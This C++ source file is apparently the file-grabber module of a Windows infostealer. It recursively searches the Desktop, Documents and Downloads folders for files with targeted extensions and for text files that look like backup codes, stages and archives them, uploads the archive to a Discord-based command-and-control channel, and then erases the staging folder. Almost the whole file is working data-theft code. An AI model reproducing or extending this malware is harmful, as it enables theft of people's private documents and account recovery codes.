#include "file_grabber.h"
#include "discord.h"
#include "utils.h"
#include "config.h"
#include <windows.h>
#include <shlobj.h>
#include <iostream>
#include <filesystem>
#include <vector>
#include <string>
#include <future>
#include <mutex>

namespace fs = std::filesystem;

namespace file_grabber {

std::mutex console_mtx;

void collect_files_recursive(const std::string& path, std::vector<std::string>& found_files, int depth) {
    if (depth > config::GRABBER_DEEP_LIMIT) return;

    WIN32_FIND_DATAA find_data;
    HANDLE hFind = FindFirstFileA((path + "\\*").c_str(), &find_data);
    
    if (hFind == INVALID_HANDLE_VALUE) return;
    
    do {
        std::string file_name = find_data.cFileName;
        if (file_name == "." || file_name == "..") continue;
        
        std::string full_path = path + "\\" + file_name;
        
        if (find_data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            collect_files_recursive(full_path, found_files, depth + 1);
        } else {
            std::string lower_name = utils::to_lower(file_name);
            
            LARGE_INTEGER fileSize;
            fileSize.LowPart = find_data.nFileSizeLow;
            fileSize.HighPart = find_data.nFileSizeHigh;
            if (fileSize.QuadPart > config::MAX_FILE_SIZE) continue;

            bool match = false;
            for (const auto& ext : config::TARGET_EXTENSIONS) {
                if (utils::ends_with(lower_name, ext)) {
                    match = true;
                    break;
                }
            }
            
            if (!match) {
                if (lower_name.find("backup") != std::string::npos && 
                    lower_name.find("code") != std::string::npos && 
                    utils::ends_with(lower_name, ".txt")) {
                    match = true;
                }
            }

            if (match) {
                found_files.push_back(full_path);
            }
        }
    } while (FindNextFileA(hFind, &find_data));
    
    FindClose(hFind);
}

// Helper for parallel staging
void stage_folder(const std::string& folder_name, const std::string& src_path, const std::string& stage_base) {
    if (!utils::dir_exists(src_path)) return;
    
    std::string sub_stage = stage_base + "\\" + folder_name;
    fs::create_directories(sub_stage);
    
    std::vector<std::string> files;
    collect_files_recursive(src_path, files, 0);
    
    for (const auto& f : files) {
        try {
            fs::copy(f, sub_stage + "\\" + fs::path(f).filename().string(), fs::copy_options::overwrite_existing);
        } catch (...) {}
    }
}

void grab_files() {
    utils::print_debug("[*] Phase 7: Launching Priority Parallel Grabber...");
    
    std::string base_temp = utils::create_temp_directory();
    if (base_temp.empty()) return;
    
    std::string stage_dir = base_temp + "\\grabber_staging";
    fs::create_directories(stage_dir);
    
    // Get special folder paths
    char desktop_path[MAX_PATH], documents_path[MAX_PATH];
    SHGetSpecialFolderPathA(NULL, desktop_path, CSIDL_DESKTOP, FALSE);
    SHGetSpecialFolderPathA(NULL, documents_path, CSIDL_PERSONAL, FALSE);
    
    std::string downloads_path = std::string(getenv("USERPROFILE")) + "\\Downloads";

    // Launch parallel scanning and staging
    auto f1 = std::async(std::launch::async, stage_folder, "Desktop", std::string(desktop_path), stage_dir);
    auto f2 = std::async(std::launch::async, stage_folder, "Documents", std::string(documents_path), stage_dir);
    auto f3 = std::async(std::launch::async, stage_folder, "Downloads", downloads_path, stage_dir);

    f1.get(); f2.get(); f3.get();

    std::string zip_path = base_temp + "\\grabber_files.zip";
    utils::print_debug("[*] Rapid archiving using tar.exe...");
    
    if (utils::tar_archive(stage_dir, zip_path)) {
        utils::print_debug("[*] Uploading grabbed files to C2...");
        
        // Count files and total size for reporting
        int total_files = 0;
        uintmax_t total_size = 0;
        try {
            for (const auto& entry : fs::recursive_directory_iterator(stage_dir)) {
                if (entry.is_regular_file()) {
                    total_files++;
                    total_size += entry.file_size();
                }
            }
        } catch (...) {}

        std::stringstream ss;
        ss << "📄 Total Files: " << total_files << "\n";
        ss << "⚖️ Total Size: " << (total_size / 1024) << " KB";
        
        bool success = discord::send_file_detailed(zip_path, "File_Grabber", ss.str());
        
        if (success) {
            utils::print_debug("[✓] Multi-threaded grabber complete!");
        }
    }
    
    // Cleanup staging
    try {
        fs::remove_all(stage_dir);
    } catch (...) {}
}

} // namespace file_grabber
